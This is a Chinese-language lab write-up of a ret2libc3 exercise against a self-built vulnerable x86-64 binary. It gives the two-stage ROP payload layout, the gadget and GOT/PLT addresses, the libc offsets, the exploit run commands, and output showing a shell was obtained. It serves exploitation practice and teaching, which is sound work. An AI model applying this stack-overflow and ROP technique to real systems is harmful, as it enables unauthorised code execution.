# ret2libc3 验证记录（x86-64）

## 目标程序

- ELF64，关闭 PIE，NX 开启，无 canary，Partial RELRO。
- 编译：gcc 4.8.5 `-O0 -fno-stack-protector -fno-pie`。
- `main`：`char s[0x60]`，`gets(s)`；只引用 `puts`（PLT），没有 `system`，也没有 `/bin/sh`。

## 思路：泄漏 libc 基址

1. 第一段：`puts(puts@got)` 泄漏 `puts` 运行时地址，返回 `_start` 重新启动程序。
2. 计算 `libc_base = leaked_puts - libc.symbols["puts"]`，进而得到 `system` 与 `/bin/sh`。
3. 第二段：`system("/bin/sh")`。

64 位下参数经 `rdi` 传递；两次调用前均插入 `ret` 做 16 字节栈对齐。

## 地址与 payload

| 项 | 地址 |
| --- | --- |
| 返回地址偏移 | `0x60 + 8 = 0x68` |
| `puts`（PLT） | `0x400430` |
| `puts@got` | `0x601018` |
| `_start` | `0x400470` |
| `pop rdi; ret` | `0x400584` |
| 对齐 `ret` | `0x400419` |

```text
# 第一段
padding(0x68) + pop rdi; ret + puts@got + ret + puts + _start

# 第二段（libc 地址由泄漏计算，随 ASLR 变化）
padding(0x68) + pop rdi; ret + binsh(libc) + ret + system(libc) + 0
```

## libc

本机 `/lib64/libc.so.6`（glibc 2.17）符号偏移：`puts=0x70530`、`system=0x43140`、`/bin/sh=0x186f89`。脚本通过 `--libc` 指定 libc 文件，默认读本机 `/lib64/libc.so.6`。

## 运行与验证（2026-12-04，本机）

```bash
make -C src/ret2libc3 clean all
.venv/bin/python src/ret2libc3/exploit.py src/ret2libc3/target
```

连跑多次均取得 shell，`id` 输出 `uid=636598(yuxin21)`；一次实际运行：`leaked puts=0x7f88f5431530`，`libc_base=0x7f88f53c1000`，`system=0x7f88f5404140`，`binsh=0x7f88f5547f89`。